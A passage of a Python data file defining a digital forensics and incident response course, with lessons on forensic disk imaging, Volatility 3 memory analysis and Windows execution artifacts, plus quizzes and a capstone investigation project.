            "expected_output": "A complete SOC investigation dossier detailing the exact breach timeline, affected user accounts, identified MITRE techniques, and actionable containment steps.",
            "difficulty": "intermediate"
        }
    },

    # ── 4. Digital Forensics & Incident Response ──────────────────────────────
    {
        "slug": "digital-forensics",
        "title": "Digital Forensics & Incident Response",
        "description": "Investigate cyber crimes and corporate intrusions: bit-stream disk imaging, Volatility RAM memory forensics, Windows artifact analysis (Registry, Prefetch, Event Logs), and court-admissible Chain of Custody.",
        "difficulty": "advanced",
        "duration_weeks": 8,
        "category": "security",
        "skills_gained": ["Forensic Bit-Stream Disk Imaging", "Volatile Memory (RAM) Analysis with Volatility", "Chain of Custody & Evidence Integrity", "Windows Artifact Forensics (Prefetch, Shimcache, LNK)", "Timeline Reconstruction & Anti-Forensics Detection", "Expert Forensic Reporting"],
        "prerequisites_text": "Understanding of operating systems, file systems (NTFS, FAT32), and computer memory.",
        "modules": [
            {
                "number": 1,
                "title": "Forensic Principles, Chain of Custody & Bit-Stream Disk Imaging",
                "description": "Understand digital evidence handling, write-blockers, cryptographic hash verification (MD5/SHA256), the Order of Volatility, and bit-stream disk imaging with dc3dd / FTK Imager.",
                "hours": 6.5,
                "level": "beginner",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Order of Volatility, Evidence Preservation & Bit-Stream Imaging",
                        "minutes": 35,
                        "content": blocks(
                            heading("The Science of Digital Forensics"),
                            text("Digital forensics is the application of scientific investigation techniques to digital crime scenes and security breaches to uncover court-admissible evidence. The golden rule of digital forensics is Evidence Integrity: never examine or modify original evidence directly; always acquire a forensically verified bit-for-bit duplicate copy."),
                            lst("Order of Volatility (RFC 3227): 1. CPU registers & cache -> 2. Routing tables & ARP cache -> 3. RAM memory -> 4. Temporary files / swap -> 5. Hard disks -> 6. Remote logs -> 7. Physical media.",
                                "Hardware Write-Blockers: Physical bridge devices that intercept write commands from the forensic workstation, guaranteeing that original hard drives cannot be altered.",
                                "Bit-Stream Copy (Raw dd / E01): An exact sector-by-sector clone including allocated files, unallocated space, slack space, and deleted records.",
                                "Chain of Custody: Legal documentation tracking who collected the evidence, when, where it was secured, and who accessed it."),
                            code("# Forensic Bit-Stream Disk Acquisition with dc3dd\ndc3dd if=/dev/sdb of=/evidence/suspect_drive.raw \\\n    hash=sha256 hash=md5 log=/evidence/imaging_audit.log \\\n    progress=on\n\n# Output verifies matching source and destination hashes:\n# [sha256] 4a1b... (source drive)\n# [sha256] 4a1b... (acquired image) -> Evidence Verified 100% Unaltered!", "bash", "Cryptographic hash match proves zero evidence tampering for court admissibility"),
                            tip("Always calculate cryptographic hashes (SHA-256 and MD5) of the original drive before and immediately after imaging. If the hashes do not match perfectly, the evidence is legally inadmissible in court."),
                            warn("Never plug a suspect USB or hard drive into a workstation without a hardware write-blocker! Windows will automatically write hidden System Volume Information folders to the drive, destroying original forensic timestamps."),
                            example("Law enforcement agencies (FBI, Interpol) follow strict Chain of Custody documentation when confiscating digital devices in financial fraud investigations."),
                            practice("Why must volatile memory (RAM) be captured before powering down a compromised computer?", "RAM is volatile; when power is lost, all unwritten data—including active encryption keys, running malware processes, and open network sockets—is permanently lost.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "According to RFC 3227 (Order of Volatility), which evidence source must be captured first during a live digital forensics response?",
                        "options": ["Volatile system memory (Registers, Cache, and RAM)", "Archival backup magnetic tapes", "Printed paper manuals", "Old CD-ROM discs"],
                        "correct": 0,
                        "explanation": "Volatile memory (CPU cache and RAM) is lost the moment power is interrupted, making it the highest priority for rapid preservation."
                    }
                ]
            },
            {
                "number": 2,
                "title": "Volatile Memory (RAM) Forensics with Volatility 3",
                "description": "Analyze physical RAM dumps with Volatility 3: extract running process trees (pstree), identify injected DLLs (malfind), reconstruct network connections, and extract plaintext passwords.",
                "hours": 7.5,
                "level": "intermediate",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Live RAM Analysis, Process Injection (malfind) & Memory Carving",
                        "minutes": 35,
                        "content": blocks(
                            heading("Memory Forensics: Peering into Active RAM"),
                            text("Modern malware is increasingly 'fileless': it executes reflective DLL injection directly into system memory processes (explorer.exe, svchost.exe) without saving malicious binaries to the hard drive. Memory forensics analyzes volatile RAM dumps to expose active memory injection, unencrypted passwords, and active network sockets invisible to standard disk inspection."),
                            lst("Volatility 3 Framework: The premier open-source memory forensic analysis tool.",
                                "windows.pslist / windows.pstree: Reconstructs parent-child process relationships to detect rogue spawned shells.",
                                "windows.malfind: Identifies memory pages with PAGE_EXECUTE_READWRITE permissions containing injected shellcode.",
                                "windows.netscan: Recovers active and closed TCP/UDP network connections, remote IPs, and owning process IDs from memory."),
                            code("# Volatility 3 Memory Forensic Investigation\n# 1. Inspect process tree for anomalous parentage:\npython3 vol.py -f memory_dump.raw windows.pstree\n\n# 2. Scan for hidden shellcode and reflective DLL injection:\npython3 vol.py -f memory_dump.raw windows.malfind\n\n# 3. Dump suspicious injected memory region to disk for binary analysis:\npython3 vol.py -f memory_dump.raw windows.malfind --dump --pid 2840", "bash", "Identified PID 2840 (notepad.exe) containing injected Meterpreter shellcode!"),
                            tip("Look for processes spawned by unnatural parents: for example, winword.exe spawning powershell.exe or cmd.exe is an immediate indicator of a weaponized document exploit."),
                            warn("Be aware of process hollowing: malware unmaps the legitimate code of a trusted process and replaces it with malicious shellcode while retaining the legitimate process name."),
                            example("Incident response teams analyzing the SolarWinds supply chain breach used Volatility memory forensics to detect memory-resident beaconing payloads."),
                            practice("What does the Volatility malfind plugin detect in a memory dump?", "malfind scans for memory segments that have execute-read-write permissions (PAGE_EXECUTE_READWRITE) and contain MZ headers or assembly instructions, revealing injected shellcode.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "What does the Volatility 3 'windows.malfind' plugin search for in a RAM memory dump?",
                        "options": ["Memory pages configured with PAGE_EXECUTE_READWRITE permissions containing injected shellcode or DLLs", "Computer desktop wallpaper images", "Deleted text in Microsoft Word", "Unsent email drafts"],
                        "correct": 0,
                        "explanation": "malfind detects anomalous memory regions that are both writable and executable, a common hallmark of process injection and fileless malware execution."
                    }
                ]
            },
            {
                "number": 3,
                "title": "Windows Artifact Forensics: Prefetch, Registry & Shimcache",
                "description": "Prove program execution and file access: analyze Windows Prefetch (.pf) files, UserAssist, LNK shortcut files, Jump Lists, Amcache, and NTFS $MFT Master File Tables.",
                "hours": 7.5,
                "level": "advanced",
                "lessons": [
                    {
                        "number": 1,
                        "title": "Proving Program Execution: Prefetch, Shimcache, LNK Files & NTFS $MFT",
                        "minutes": 35,
                        "content": blocks(
                            heading("Windows Artifact Forensics: Proof of Execution"),
                            text("When an adversary claims 'I never ran that malware,' Windows forensic artifacts prove otherwise. Windows operating systems continuously record operational telemetry into specialized binary artifacts to optimize performance, creating a rich forensic trail of every program executed and file accessed."),
                            lst("Windows Prefetch (.pf): Proves program execution. Records the application executable name, run count, first execution timestamp, and the last 8 execution timestamps.",
                                "Shimcache (AppCompatCache): Part of the Application Compatibility Database in the SYSTEM registry hive; tracks executed binary file paths, sizes, and last modified times.",
                                "LNK Shortcut Files & Jump Lists: Prove file opening; records target file path, drive serial number, and MAC addresses of remote network shares.",
                                "NTFS $MFT (Master File Table): Records creation, modification, access, and MFT record change timestamps ($STANDARD_INFORMATION vs $FILE_NAME, exposing timestomping anti-forensics)."),
                            code("# Parsing Windows Prefetch Files with PECmd (Eric Zimmerman tools)\nPECmd.exe -f C:\\Windows\\Prefetch\\MALWARE.EXE-A1B2C3D4.pf\n\n# Output provides conclusive evidence of execution:\n# Executable Name: MALWARE.EXE\n# Run Count: 3\n# Last Run Time: 2025-03-14 22:15:02 UTC\n# Files Loaded: C:\\Windows\\System32\\ws2_32.dll, C:\\Users\\victim\\secret_database.kdbx", "bash", "Conclusively proved suspect executed malware and accessed password database"),
                            tip("Detect 'Timestomping' (where malware alters file dates) by comparing $STANDARD_INFORMATION timestamps with $FILE_NAME timestamps in the NTFS $MFT. Attackers rarely forge $FILE_NAME timestamps!"),
                            warn("Be aware that Windows Server operating systems disable Prefetch by default to optimize server disk I/O; on servers, rely on Shimcache, Amcache, and Security Event Log 4688 instead."),
                            example("Forensic investigators in corporate intellectual property theft cases analyze USBSTOR registry keys and LNK files to prove an employee copied trade secrets to an external thumb drive."),
                            practice("What forensic evidence does a Windows Prefetch file provide?", "A Prefetch file conclusively proves that an executable was launched on the system, providing its execution count, timestamps, and a list of all DLLs and files loaded during execution.")
                        )
                    }
                ],
                "quiz": [
                    {
                        "question": "Which Windows operating system artifact provides definitive proof that a specific executable program was launched, including its run count and execution timestamps?",
                        "options": ["Windows Prefetch (.pf) files", "The Windows recycle bin icon", "The browser cookies folder", "The desktop background image"],
                        "correct": 0,
                        "explanation": "Windows Prefetch files record executable launches, run counts, execution timestamps, and loaded file references to optimize application loading speed."
                    }
                ]
            }
        ],
        "project": {
            "title": "Comprehensive Cyber Crime Digital Forensic Investigation",
            "description": "Perform an end-to-end digital forensics investigation on a simulated breach case: verify evidence hash integrity and chain of custody, parse a memory dump using Volatility 3 to detect process injection, analyze Windows Prefetch and LNK artifacts to prove program execution, and author an expert witness forensic report.",
            "objective": "Demonstrate professional forensic evidence acquisition, memory analysis, and courtroom-ready reporting.",
            "requirements": ["Evidence acquisition verification log with SHA-256 hashes", "Volatility 3 memory analysis report isolating injected process PID", "Windows Prefetch and Shimcache timeline of executed tools", "Formal Expert Digital Forensics Investigation Report"],
            "steps": ["Verify cryptographic hash of evidence image against master custody log", "Run Volatility plugins (pstree, malfind, netscan) on memory dump", "Extract Windows artifacts to establish exact timeline of adversary actions", "Draft final forensic findings report adhering to court admissibility standards"],
            "expected_output": "An authoritative digital forensics report establishing the exact timeline, tools executed, exfiltrated files, and legal proof of integrity.",
            "difficulty": "advanced"
        }
    }
]
